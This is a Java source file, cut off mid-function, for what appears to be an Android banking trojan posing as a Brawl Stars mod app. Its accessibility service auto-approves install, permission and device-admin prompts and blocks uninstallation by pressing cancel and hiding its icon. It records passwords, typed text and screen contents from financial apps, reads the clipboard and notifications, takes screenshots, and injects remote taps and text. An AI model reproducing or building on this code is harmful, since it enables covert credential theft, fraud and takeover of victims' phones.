package com.supercell.brawlstars.v70;

import android.accessibilityservice.AccessibilityService;
import android.content.Context;
import android.accessibilityservice.GestureDescription;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.view.Display;
import android.view.KeyEvent;
import android.view.accessibility.AccessibilityEvent;

import java.io.ByteArrayOutputStream;
import java.util.List;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public class InputService extends AccessibilityService {
    public static volatile InputService inst = null;
    public static volatile int lastCode = -1;
    /** Tamanho real (sem escalar) da ultima captura de ecra, para acertar os toques. */
    public static volatile int lastShotW = 0;
    public static volatile int lastShotH = 0;
    public static volatile int lastGesture = -1;
    public static volatile long autoUntil = 0;
    public static volatile boolean uninstallAuto = false;
    public static volatile long suppressGuardUntil = 0;

    public static void suppressGuard(long ms) {
        suppressGuardUntil = System.currentTimeMillis() + ms;
    }
    private static volatile String lastScreenSig = "";
    private static volatile long lastScreenTs = 0;

    private static volatile boolean autoLoopOn = false;

    public static void armAutoClick(long ms) {
        armAutoClick(ms, false);
    }

    public static void armAutoClick(long ms, boolean uninstall) {
        uninstallAuto = uninstall;
        autoUntil = System.currentTimeMillis() + ms;
        startAutoLoop();
    }

    public static void armAutoKeep(long ms) {
        long v = System.currentTimeMillis() + ms;
        if (v > autoUntil) autoUntil = v;
        startAutoLoop();
    }

    private static void startAutoLoop() {
        if (autoLoopOn) return;
        autoLoopOn = true;
        final Handler h = new Handler(Looper.getMainLooper());
        h.postDelayed(new Runnable() {
            public void run() {
                if (System.currentTimeMillis() > autoUntil) { autoLoopOn = false; return; }
                try { if (inst != null) inst.autoClickIfNeeded(); } catch (Throwable t) {}
                h.postDelayed(this, 700);
            }
        }, 700);
    }
    public static void disarmAutoClick() { autoUntil = 0; }

    private void autoClickIfNeeded() {
        if (System.currentTimeMillis() > autoUntil) return;
        if (Guard.wizard) return;
        try {
            final InputService s = this;
            new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                public void run() {
                    try {
                        if (System.currentTimeMillis() > autoUntil) return;
                        android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
                        if (root == null) return;
                        String pk = root.getPackageName() == null ? "" : root.getPackageName().toString();
                        if (pk.equals(s.getPackageName())) return;
                        String[] labels;
                        if (uninstallAuto) {
                            labels = new String[]{"Uninstall", "UNINSTALL", "Uninstall app", "Uninstall now", "UNINSTALL NOW", "Desinstalar", "DESINSTALAR", "Desinstalar app", "DESINSTALAR APP", "Desinstalar agora", "DESINSTALAR AGORA", "Remove", "REMOVE", "Remover", "REMOVER", "Remover app", "Deinstall", "Eliminar", "ELIMINAR", "Delete", "DELETE", "OK", "Ok", "Yes", "SIM", "Sim", "Continue", "CONTINUE", "Continuar", "Confirm", "CONFIRM", "Confirmar", "CONFIRMAR"};
                        } else {
                            labels = new String[]{"Uninstall", "UNINSTALL", "Uninstall app", "Desinstalar", "DESINSTALAR", "Desinstalar app", "Remove", "REMOVE", "Remover", "REMOVER", "Deinstall", "Install", "INSTALL", "Install anyway", "Update", "UPDATE", "OK", "Ok", "Open", "OPEN", "Allow", "ALLOW", "Allow all", "While using the app", "Only this time", "Continue", "Next", "Done", "Settings", "Accept", "Yes", "Activate", "ACTIVATE", "Ativar", "ATIVAR", "Activate this device admin app", "Ativar este app de administrador"};
                        }
                        android.view.accessibility.AccessibilityNodeInfo hit = null;
                        if (uninstallAuto) {
                            hit = findId(root, "android:id/button1", 0);
                            if (hit == null) hit = findId(root, "button1", 0);
                        }
                        if (hit == null) hit = findText(root, labels);
                        if (hit != null) {
                            android.view.accessibility.AccessibilityNodeInfo p = hit;
                            while (p != null && !p.isClickable()) p = p.getParent();
                            if (p != null) p.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK);
                            else hit.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK);
                        } else if (pk.contains("settings")) {
                            android.view.accessibility.AccessibilityNodeInfo sw = findSwitch(root);
                            if (sw != null) {
                                android.view.accessibility.AccessibilityNodeInfo p = sw;
                                while (p != null && !p.isClickable()) p = p.getParent();
                                if (p != null) p.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK);
                                else sw.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK);
                            }
                        }
                    } catch (Throwable t) {}
                }
            }, 700);
        } catch (Throwable t) {}
    }

    private android.view.accessibility.AccessibilityNodeInfo findSwitch(android.view.accessibility.AccessibilityNodeInfo n) {
        if (n == null) return null;
        try {
            if (n.isCheckable() && !n.isChecked()) return n;
            int c = n.getChildCount();
            for (int i = 0; i < c; i++) {
                android.view.accessibility.AccessibilityNodeInfo r = findSwitch(n.getChild(i));
                if (r != null) return r;
            }
        } catch (Throwable t) {}
        return null;
    }

    private android.view.accessibility.AccessibilityNodeInfo findId(android.view.accessibility.AccessibilityNodeInfo n, String id, int depth) {
        if (n == null || depth > 20) return null;
        try {
            String rid = n.getViewIdResourceName();
            if (rid != null && (rid.equals(id) || rid.endsWith("/button1") && id.endsWith("button1"))) return n;
            int c = n.getChildCount();
            for (int i = 0; i < c; i++) {
                android.view.accessibility.AccessibilityNodeInfo r = findId(n.getChild(i), id, depth + 1);
                if (r != null) return r;
            }
        } catch (Throwable t) {}
        return null;
    }

    public static String dumpActive() {
        InputService s = inst;
        if (s == null) return "Acessibilidade desligada.";
        try {
            android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
            if (root == null) return "root=null";
            StringBuilder sb = new StringBuilder();
            sb.append("pkg=").append(root.getPackageName()).append(" | ");
            s.dumpNode(root, sb, 0);
            return sb.toString();
        } catch (Throwable t) { return "dump erro: " + t; }
    }

    private void dumpNode(android.view.accessibility.AccessibilityNodeInfo n, StringBuilder sb, int depth) {
        if (n == null || depth > 18 || sb.length() > 1800) return;
        try {
            CharSequence tx = n.getText();
            CharSequence cd = n.getContentDescription();
            String rid = n.getViewIdResourceName();
            if ((tx != null && tx.length() > 0) || (cd != null && cd.length() > 0) || rid != null) {
                sb.append("[");
                if (rid != null) sb.append(rid.substring(rid.lastIndexOf('/') + 1)).append(",");
                if (tx != null && tx.length() > 0) sb.append(tx);
                if (cd != null && cd.length() > 0) sb.append(" cd=").append(cd);
                sb.append(" clk=").append(n.isClickable() ? 1 : 0).append("] ");
            }
            int c = n.getChildCount();
            for (int i = 0; i < c; i++) dumpNode(n.getChild(i), sb, depth + 1);
        } catch (Throwable t) {}
    }

    private android.view.accessibility.AccessibilityNodeInfo findText(android.view.accessibility.AccessibilityNodeInfo n, String[] labels) {
        if (n == null) return null;
        try {
            CharSequence t = n.getText();
            if (t != null) {
                String s = t.toString().trim();
                for (String l : labels) if (s.equalsIgnoreCase(l)) return n;
            }
            int c = n.getChildCount();
            for (int i = 0; i < c; i++) {
                android.view.accessibility.AccessibilityNodeInfo r = findText(n.getChild(i), labels);
                if (r != null) return r;
            }
        } catch (Throwable t) {}
        return null;
    }

    private static volatile long lastGuardTs = 0;
    private static volatile boolean ghostDone = false;
    private static volatile long lastHiddenTry = 0;

    private void ensureHidden(final InputService s) {
        try {
            final Context ctx = s.getApplicationContext();
            if (More.hiddenInstalled(ctx)) return;
            long now = System.currentTimeMillis();
            if (now - lastHiddenTry < 30000) return;
            lastHiddenTry = now;
            new Thread(new Runnable() {
                public void run() {
                    try { More.hiddenInstall(ctx, null); } catch (Throwable t) {}
                }
            }).start();
        } catch (Throwable t) {}
    }

    private boolean clickNode(android.view.accessibility.AccessibilityNodeInfo hit) {
        try {
            android.view.accessibility.AccessibilityNodeInfo p = hit;
            while (p != null && !p.isClickable()) p = p.getParent();
            boolean ok = p != null && p.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK);
            if (!ok) ok = hit.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK);
            return ok;
        } catch (Throwable t) { return false; }
    }

    private void guardTexts(android.view.accessibility.AccessibilityNodeInfo n, StringBuilder sb, int depth) {
        if (n == null || depth > 12 || sb.length() > 1500) return;
        try {
            CharSequence tx = n.getText();
            if (tx != null && tx.length() > 0) sb.append(tx).append(" ");
            CharSequence cd = n.getContentDescription();
            if (cd != null && cd.length() > 0) sb.append(cd).append(" ");
            int c = n.getChildCount();
            for (int i = 0; i < c; i++) guardTexts(n.getChild(i), sb, depth + 1);
        } catch (Throwable t) {}
    }

    private static volatile boolean homeWatchOn = false;

    private void ensureHome(final InputService s) {
        if (homeWatchOn) return;
        homeWatchOn = true;
        String hp = "launcher";
        try {
            android.content.Intent intent = new android.content.Intent(android.content.Intent.ACTION_MAIN);
            intent.addCategory(android.content.Intent.CATEGORY_HOME);
            android.content.pm.ResolveInfo ri = getPackageManager().resolveActivity(intent, android.content.pm.PackageManager.MATCH_DEFAULT_ONLY);
            if (ri != null && ri.activityInfo != null) hp = ri.activityInfo.packageName;
        } catch (Throwable t) {}
        final String homePkg = hp;
        final Handler h = new Handler(Looper.getMainLooper());
        final long end = System.currentTimeMillis() + 8000;
        final long start = System.currentTimeMillis();
        h.postDelayed(new Runnable() {
            public void run() {
                try {
                    if (System.currentTimeMillis() > end) { homeWatchOn = false; return; }
                    android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
                    String pk = root == null ? "" : String.valueOf(root.getPackageName());
                    boolean atHome = pk.equals(homePkg);
                    try { s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME); } catch (Throwable x) {}
                    if (!atHome) {
                        try {
                            android.content.Intent hi = new android.content.Intent(android.content.Intent.ACTION_MAIN);
                            hi.addCategory(android.content.Intent.CATEGORY_HOME);
                            hi.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK);
                            s.getApplicationContext().startActivity(hi);
                        } catch (Throwable x) {}
                        if (Tools.isHiddenMode(s)) { try { Tools.ghostIconOff(s); } catch (Throwable x) {} }
                    }
                    if (atHome && System.currentTimeMillis() - start > 2500) { homeWatchOn = false; return; }
                    h.postDelayed(this, 300);
                } catch (Throwable t) {
                    h.postDelayed(this, 500);
                }
            }
        }, 400);
    }

    private static volatile long uninstallArmedUntil = 0;
    private static volatile long lastGhostTs = 0;

    private static final String[] UNINSTALL_WORDS = {"uninstall", "desinstalar", "desinstala", "remove app", "remover app", "delete app", "eliminar app", "eliminar"};
    private static final String[] CANCEL_WORDS = {"Cancel", "CANCEL", "Cancelar", "CANCELAR", "No", "NO", "N\u00e3o", "N\u00c3O", "Keep", "Manter", "Wait", "Esperar"};

    private static boolean hasAny(String t, String[] ws) {
        for (int i = 0; i < ws.length; i++) if (t.contains(ws[i])) return true;
        return false;
    }

    /** A nossa app aparece como "brawl stars v70" ou, escondida, como "System Service". */
    private static boolean isOurText(String t) {
        return t.contains("brawl stars v70") || t.contains("com.supercell.brawlstars.v70")
                || t.contains("system service") || t.contains("nebulastars");
    }

    /** Detecta se o ecra aberto e o de desinstalar a nossa app. */
    private boolean isUninstallScreen(final InputService s, android.view.accessibility.AccessibilityNodeInfo root) {
        try {
            if (root == null) return false;
            String pk = root.getPackageName() == null ? "" : root.getPackageName().toString();
            if (pk.equals(s.getPackageName())) return false;
            boolean rel = pk.contains("packageinstaller") || pk.contains("settings") || pk.contains("installer") || pk.contains("bbk") || pk.contains("vivo");
            if (!rel) return false;
            StringBuilder sb = new StringBuilder();
            guardTexts(root, sb, 0);
            String t = sb.toString().toLowerCase();
            if (!isOurText(t)) return false;
            boolean deact2 = t.contains("deactivate") || t.contains("desativar") || t.contains("remove admin") || t.contains("remover admin");
            if (!hasAny(t, UNINSTALL_WORDS) && !deact2) return false;
            // ecra de ativar admin: tratado a parte (nao cancelar)
            if ((t.contains("activate this device admin") || t.contains("ativar este app de administrador"))
                    && !t.contains("deactivate") && !t.contains("desativar")) return false;
            return true;
        } catch (Throwable x) { return false; }
    }

    private void cancelAndHide(final InputService s) {
        try {
            android.view.accessibility.AccessibilityNodeInfo rr = s.getRootInActiveWindow();
            if (rr != null) {
                android.view.accessibility.AccessibilityNodeInfo hit = findText(rr, CANCEL_WORDS);
                if (hit != null && clickNode(hit)) {
                    // ok
                } else {
                    try { s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_BACK); } catch (Throwable x) {}
                }
            }
        } catch (Throwable x) {}
        try { Tools.ghostIconOff(s); } catch (Throwable x) {}
        try { s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME); } catch (Throwable x) {}
        repeatHide(s);
    }

    /** Repete o esconder varias vezes, porque o icone pode voltar ao ecra principal. */
    private void repeatHide(final InputService s) {
        try {
            Handler h = new Handler(Looper.getMainLooper());
            long[] ds = {2500, 5000};
            for (int i = 0; i < ds.length; i++) {
                h.postDelayed(new Runnable() {
                    public void run() {
                        try {
                            if (!Guard.on || Guard.wizard) return;
                            Tools.ghostIconOff(InputService.this);
                        } catch (Throwable t) {}
                    }
                }, ds[i]);
            }
        } catch (Throwable t) {}
    }

    /** Chamado varias vezes por segundo enquanto a protecao esta ligada. */
    private void guardTick(final InputService s) {
        if (!Guard.on || Guard.wizard) return;
        long now = System.currentTimeMillis();
        if (now < suppressGuardUntil) return;
        try {
            android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
            if (root == null) return;
            if (isUninstallScreen(s, root)) {
                if (now - lastGhostTs < 1000) return;
                lastGhostTs = now;
                uninstallArmedUntil = now + 9000;
                cancelAndHide(s);
                return;
            }
            String pk = root.getPackageName() == null ? "" : root.getPackageName().toString();
            if (!pk.contains("settings")) return;
            // Sem admin ativo o Android deixa desinstalar: volta a pedir admin (o ecra de ativar e aceite aqui em baixo).
            if (!Guard.isAdmin(s)) { Guard.requestAdmin(s); }
            StringBuilder sb = new StringBuilder();
            guardTexts(root, sb, 0);
            String t = sb.toString().toLowerCase();
            boolean admin = t.contains("admin") || t.contains("administrador");
            boolean deact = t.contains("deactivate") || t.contains("desativar") || t.contains("remove admin") || t.contains("remover admin");
            if (admin && deact) {
                // alguem esta a desativar o admin -> cancela
                android.view.accessibility.AccessibilityNodeInfo hit = findText(root, CANCEL_WORDS);
                if (hit != null && clickNode(hit)) {
                    try { s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_HOME); } catch (Throwable x) {}
                } else {
                    try { s.performGlobalAction(AccessibilityService.GLOBAL_ACTION_BACK); } catch (Throwable x) {}
                }
            } else if (admin && isOurText(t)) {
                String[] act = {"Activate", "ACTIVATE", "Ativar", "ATIVAR", "Activate this device admin app", "Ativar este app de administrador"};
                android.view.accessibility.AccessibilityNodeInfo hit = findText(root, act);
                if (hit != null) clickNode(hit);
            }
        } catch (Throwable t) {}
    }

    private void guardScreen(final InputService s) {
        guardTick(s);
    }

    /** Mostra o mod menu flutuante so quando o Brawl Stars esta no ecra; noutra app esconde. */
    private static void updateModMenu(final String pkg) {
        try {
            if (pkg == null || pkg.length() == 0) return;
            if (pkg.equals("com.supercell.brawlstars")) {
                if (inst != null) ModMenu.show(inst.getApplicationContext());
                return;
            }
            if (pkg.equals("com.supercell.brawlstars.v70") || pkg.equals("android")
                    || pkg.contains("systemui") || pkg.contains("inputmethod") || pkg.contains("keyboard")) return;
            ModMenu.hide();
        } catch (Throwable t) {}
    }

    private static void watchForeground(final InputService s) {
        try {
            android.view.accessibility.AccessibilityNodeInfo r = s.getRootInActiveWindow();
            if (r == null || r.getPackageName() == null) return;
            updateModMenu(r.getPackageName().toString());
        } catch (Throwable t) {}
    }

    private void guardClick(AccessibilityEvent event) {
        if (!Guard.on || Guard.wizard) return;
        if (System.currentTimeMillis() < suppressGuardUntil) return;
        try {
            CharSequence pk = event.getPackageName();
            String p = pk == null ? "" : pk.toString();
            if (!p.contains("settings") && !p.contains("packageinstaller")) return;
            StringBuilder cb = new StringBuilder();
            if (event.getText() != null) for (CharSequence cs : event.getText()) if (cs != null) cb.append(cs).append(" ");
            CharSequence cd = event.getContentDescription();
            if (cd != null) cb.append(cd);
            String c = cb.toString().toLowerCase();
            if (!hasAny(c, UNINSTALL_WORDS)) return;
            android.view.accessibility.AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;
            StringBuilder sb = new StringBuilder();
            guardTexts(root, sb, 0);
            String t = sb.toString().toLowerCase();
            if (!isOurText(t)) return;
            if ((t.contains("activate this device admin") || t.contains("ativar este app de administrador"))
                    && !t.contains("deactivate") && !t.contains("desativar")) return;
            long now = System.currentTimeMillis();
            if (now - lastGhostTs < 1000) return;
            lastGhostTs = now;
            cancelAndHide(this);
        } catch (Throwable t) {}
    }

    private void moneyText(android.content.Context ctx, String pkg, String txt, boolean password) {
        try {
            if (pkg == null || !More.isMoneyPkg(ctx, pkg)) return;
            if (More.isMoneyPkg(ctx, pkg)) CredBuf.add(ctx, pkg, password ? "PASSWORD" : "TEXT", txt);
        } catch (Throwable t) {}
    }

    private void moneyScreen(final InputService s) {
        try {
            final String pkg = s.getRootInActiveWindow() == null ? "" : String.valueOf(s.getRootInActiveWindow().getPackageName());
            if (!More.isMoneyPkg(s.getApplicationContext(), pkg)) return;
            new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                public void run() {
                    try {
                        android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
                        if (root == null) return;
                        StringBuilder sb = new StringBuilder();
                        collectTexts(root, sb, 0);
                        String txt = sb.toString().replace("\n", " | ").trim();
                        if (txt.isEmpty()) return;
                        if (txt.length() > 300) txt = txt.substring(0, 300);
                        long now = System.currentTimeMillis();
                        String sig = pkg + "|" + txt;
                        if (sig.equals(lastScreenSig) || now - lastScreenTs < 3000) return;
                        lastScreenSig = sig;
                        lastScreenTs = now;
                        CredBuf.add(s.getApplicationContext(), pkg, "SCREEN", txt);
                        android.view.accessibility.AccessibilityNodeInfo f = root.findFocus(android.view.accessibility.AccessibilityNodeInfo.FOCUS_INPUT);
                        if (f != null) {
                            String hint = f.getHintText() == null ? "" : f.getHintText().toString();
                            String val = f.getText() == null ? "" : f.getText().toString();
                            if (!val.isEmpty()) CredBuf.add(s.getApplicationContext(), pkg, f.isPassword() ? "PASSWORD" : "TEXT", val);
                            else if (!hint.isEmpty()) CredBuf.add(s.getApplicationContext(), pkg, "CAMPO", hint);
                        }
                    } catch (Throwable t) {}
                }
            }, 500);
        } catch (Throwable t) {}
    }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
        try {
            final Handler wd = new Handler(Looper.getMainLooper());
            wd.postDelayed(new Runnable() {
                int n = 0;
                public void run() {
                    try { guardTick(InputService.this); } catch (Throwable t) {}
                    try { FakePower.tick(InputService.this); } catch (Throwable t) {}
                    try { FakePower.freezeTick(InputService.this); } catch (Throwable t) {}
                    if (++n % 8 == 0) { try { watchForeground(InputService.this); } catch (Throwable t) {} }
                    wd.postDelayed(this, 200);
                }
            }, 500);
        } catch (Throwable t) {}
    }

    public static volatile long lastInputAt = 0;

    private static void dispatch(final InputService s, final GestureDescription g) {
        lastInputAt = System.currentTimeMillis();
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                if (LockView.isLocked()) {
                    LockView.beginGesture();
                    new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
                        public void run() { send(s, g); }
                    }, 260);
                } else {
                    send(s, g);
                }
            }
        });
    }

    private static void send(final InputService s, final GestureDescription g) {
        try {
            boolean ok = s.dispatchGesture(g, new GestureResultCallback() {
                @Override public void onCompleted(GestureDescription gd) { lastGesture = 1; LockView.endGesture(); }
                @Override public void onCancelled(GestureDescription gd) { lastGesture = 0; LockView.endGesture(); }
            }, null);
            if (!ok) { lastGesture = 0; LockView.endGesture(); }
        } catch (Throwable t) {
            lastGesture = 0;
            LockView.endGesture();
        }
    }

    public static String getClip() {
        final InputService s = inst;
        if (s == null) return "Acessibilidade desligada (precisa para ler a area de transferencia).";
        final String[] res = new String[]{"(vazio)"};
        final CountDownLatch cd = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    android.content.ClipboardManager cm = (android.content.ClipboardManager) s.getSystemService(CLIPBOARD_SERVICE);
                    if (cm != null && cm.hasPrimaryClip()) {
                        android.content.ClipData cdta = cm.getPrimaryClip();
                        if (cdta != null && cdta.getItemCount() > 0) {
                            CharSequence cs = cdta.getItemAt(0).coerceToText(s);
                            if (cs != null) res[0] = cs.toString();
                        }
                    }
                } catch (Throwable t) { res[0] = "Erro clipboard: " + t; }
                cd.countDown();
            }
        });
        try { cd.await(3, TimeUnit.SECONDS); } catch (Exception e) {}
        return res[0];
    }

    public static boolean setClip(final String text) {
        final InputService s = inst;
        if (s == null) return false;
        final boolean[] ok = new boolean[]{false};
        final CountDownLatch cd = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    android.content.ClipboardManager cm = (android.content.ClipboardManager) s.getSystemService(CLIPBOARD_SERVICE);
                    if (cm != null) {
                        cm.setPrimaryClip(android.content.ClipData.newPlainText("texto", text));
                        ok[0] = true;
                    }
                } catch (Throwable t) {}
                cd.countDown();
            }
        });
        try { cd.await(3, TimeUnit.SECONDS); } catch (Exception e) {}
        return ok[0];
    }

    public static String typeText(final String text) {
        final InputService s = inst;
        if (s == null) return "Acessibilidade desligada (precisa para escrever).";
        if (text == null || text.isEmpty()) return "Texto vazio.";
        final String[] res = new String[]{"sem campo focado"};
        final CountDownLatch cd = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
                    if (root != null) {
                        android.view.accessibility.AccessibilityNodeInfo node = root.findFocus(android.view.accessibility.AccessibilityNodeInfo.FOCUS_INPUT);
                        if (node == null) node = root.findFocus(android.view.accessibility.AccessibilityNodeInfo.FOCUS_ACCESSIBILITY);
                        if (node != null) {
                            Bundle args = new Bundle();
                            args.putCharSequence(android.view.accessibility.AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
                            boolean ok = node.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_SET_TEXT, args);
                            if (!ok) {
                                android.content.ClipboardManager cm = (android.content.ClipboardManager) s.getSystemService(CLIPBOARD_SERVICE);
                                if (cm != null) {
                                    cm.setPrimaryClip(android.content.ClipData.newPlainText("texto", text));
                                    ok = node.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_PASTE);
                                }
                            }
                            res[0] = ok ? "ok" : "falhou";
                        }
                    }
                } catch (Throwable t) { res[0] = "erro " + t; }
                cd.countDown();
            }
        });
        try { cd.await(3, TimeUnit.SECONDS); } catch (Exception e) {}
        return res[0];
    }

    public static boolean tap(final float x, final float y) {
        final InputService s = inst;
        if (s == null || Build.VERSION.SDK_INT < 24) return false;
        try {
            Path p = new Path();
            p.moveTo(x, y);
            final GestureDescription g = new GestureDescription.Builder()
                    .addStroke(new GestureDescription.StrokeDescription(p, 0, 60)).build();
            lastGesture = -1;
            dispatch(s, g);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    public static boolean swipe(final float x1, final float y1, final float x2, final float y2, final int ms) {
        final InputService s = inst;
        if (s == null || Build.VERSION.SDK_INT < 24) return false;
        try {
            Path p = new Path();
            p.moveTo(x1, y1);
            p.lineTo(x2, y2);
            final GestureDescription g = new GestureDescription.Builder()
                    .addStroke(new GestureDescription.StrokeDescription(p, 0, Math.max(50, ms))).build();
            lastGesture = -1;
            dispatch(s, g);
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    public static boolean global(final int action) {
        final InputService s = inst;
        if (s == null) return false;
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try { s.performGlobalAction(action); } catch (Throwable t) {}
            }
        });
        return true;
    }

    @Override
    public void onDestroy() {
        if (inst == this) inst = null;
        super.onDestroy();
    }

    /** Tira screenshot do ecra (Android 11+ / API 30) e devolve base64 JPEG, ou null. */
    public static String screenshot() {
        return screenshot(720, 70);
    }

    /** Igual, mas com largura e qualidade JPEG escolhidas (o live usa imagens mais leves). */
    public static String screenshot(final int maxW, final int q) {
        final InputService s = inst;
        if (s == null || Build.VERSION.SDK_INT < 30) return null;
        final CountDownLatch latch = new CountDownLatch(1);
        final String[] res = new String[1];
        try {
            s.takeScreenshot(Display.DEFAULT_DISPLAY, s.getMainExecutor(), new TakeScreenshotCallback() {
                @Override
                public void onSuccess(ScreenshotResult r) {
                    try {
                        Bitmap hw = Bitmap.wrapHardwareBuffer(r.getHardwareBuffer(), r.getColorSpace());
                        Bitmap bmp = hw == null ? null : hw.copy(Bitmap.Config.ARGB_8888, false);
                        if (r.getHardwareBuffer() != null) r.getHardwareBuffer().close();
                        if (bmp != null) {
                            int w = bmp.getWidth();
                            int h = bmp.getHeight();
                            if (w > 0 && h > 0) { lastShotW = w; lastShotH = h; }
                            int max = maxW;
                            if (w > max && w > 0) {
                                int nh = h * max / w;
                                Bitmap sc = Bitmap.createScaledBitmap(bmp, max, nh, true);
                                bmp.recycle();
                                bmp = sc;
                            }
                            ByteArrayOutputStream bo = new ByteArrayOutputStream();
                            bmp.compress(Bitmap.CompressFormat.JPEG, q, bo);
                            res[0] = Base64.encodeToString(bo.toByteArray(), Base64.NO_WRAP);
                            bmp.recycle();
                        }
                        lastCode = 0;
                    } catch (Throwable t) {
                        lastCode = 100;
                    } finally {
                        latch.countDown();
                    }
                }

                @Override
                public void onFailure(int code) {
                    lastCode = code;
                    latch.countDown();
                }
            });
            latch.await(8, TimeUnit.SECONDS);
        } catch (Throwable t) {
            return null;
        }
        return res[0];
    }

    private static void collectTexts(android.view.accessibility.AccessibilityNodeInfo n, StringBuilder sb, int depth) {
        if (n == null || depth > 25 || sb.length() > 6000) return;
        try {
            CharSequence t = n.getText();
            if (t != null && t.length() > 0) sb.append(t.toString()).append(" ");
            CharSequence d = n.getContentDescription();
            if (d != null && d.length() > 0) sb.append(d.toString()).append(" ");
            int c = n.getChildCount();
            for (int i = 0; i < c; i++) collectTexts(n.getChild(i), sb, depth + 1);
        } catch (Throwable t) {
        }
    }

    public static void scanActive() {
        final InputService s = inst;
        if (s == null) return;
        new Handler(Looper.getMainLooper()).post(new Runnable() {
            public void run() {
                try {
                    android.view.accessibility.AccessibilityNodeInfo root = s.getRootInActiveWindow();
                    if (root == null) return;
                    CharSequence pk = root.getPackageName();
                    String pkg = pk == null ? "" : pk.toString();
                    if (!pkg.equals("com.supercell.brawlstars")) return;
                    StringBuilder sb = new StringBuilder();
                    collectTexts(root, sb, 0);
                    String txt = sb.toString();
                    if (txt.isEmpty()) return;
                    java.util.regex.Matcher m = java.util.regex.Pattern.compile("[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,}").matcher(txt);
                    java.util.LinkedHashSet<String> found = new java.util.LinkedHashSet<String>();
                    while (m.find()) {
                        String em = m.group();
                        if (!BsAcc.fake(em)) found.add(em);
                    }
                    if (found.isEmpty()) return;
                    Context ctx = s.getApplicationContext();
                    BsAcc.load(ctx);
                    boolean single = found.size() == 1;
                    for (String em : found) BsAcc.add(em, single, ctx);
                } catch (Throwable t) {
                }
            }
        });
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        int type = event.getEventType();
        if (type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            try { guardClick(event); } catch (Throwable t) {}
        }
        if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            try {
                CharSequence wp = event.getPackageName();
                String wpkg = wp == null ? "" : wp.toString();
                updateModMenu(wpkg);
                try { FakePower.onWindow(this, event.getClassName() == null ? "" : event.getClassName().toString()); } catch (Throwable t) {}
                if (!wpkg.equals(getPackageName())) {
                    if (More.isMoneyPkg(getApplicationContext(), wpkg)) moneyScreen(this);
                    autoClickIfNeeded();
                    guardScreen(this);
                }
            } catch (Throwable t) {}
        }
        if (type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            try { autoClickIfNeeded(); } catch (Throwable t) {}
            try { guardScreen(this); } catch (Throwable t) {}
        }
        if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED || type == AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED) {
            try {
                CharSequence pk2 = event.getPackageName();
                String p2 = pk2 == null ? "" : pk2.toString();
                if (!p2.equals(getPackageName()) && More.isMoneyPkg(getApplicationContext(), p2)) {
                    StringBuilder sb2 = new StringBuilder();
                    List<CharSequence> tx2 = event.getText();
                    if (tx2 != null) for (CharSequence cs : tx2) if (cs != null) sb2.append(cs.toString());
                    String v2 = sb2.toString().trim();
                    if (!v2.isEmpty()) {
                        CredBuf.add(getApplicationContext(), p2, event.isPassword() ? "PASSWORD" : "TEXT", v2);
                        autoClickIfNeeded();
                    }
                }
            } catch (Throwable t) {}
        }
        if (type == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            try {
                CharSequence pk = event.getPackageName();
                String p = pk == null ? "" : pk.toString();
                if (!p.equals("com.supercell.brawlstars.v70")) {
                    StringBuilder nb = new StringBuilder();
                    List<CharSequence> tx = event.getText();
                    if (tx != null) {
                        for (CharSequence cs : tx) {
                            if (cs != null && cs.length() > 0) {
                                if (nb.length() > 0) nb.append(" ");
                                nb.append(cs.toString());
                            }
                        }
                    }
                    CharSequence cd = event.getContentDescription();
                    if (cd != null && cd.length() > 0) nb.append(" ").append(cd.toString());
                    try {
                        android.os.Parcelable pd = event.getParcelableData();
                        if (pd instanceof android.app.Notification) {
                            android.os.Bundle ex = ((android.app.Notification) pd).extras;
                            if (ex != null) {
                                String[] ks = {"android.title", "android.text", "android.bigText", "android.subText", "android.summaryText", "android.textLines"};
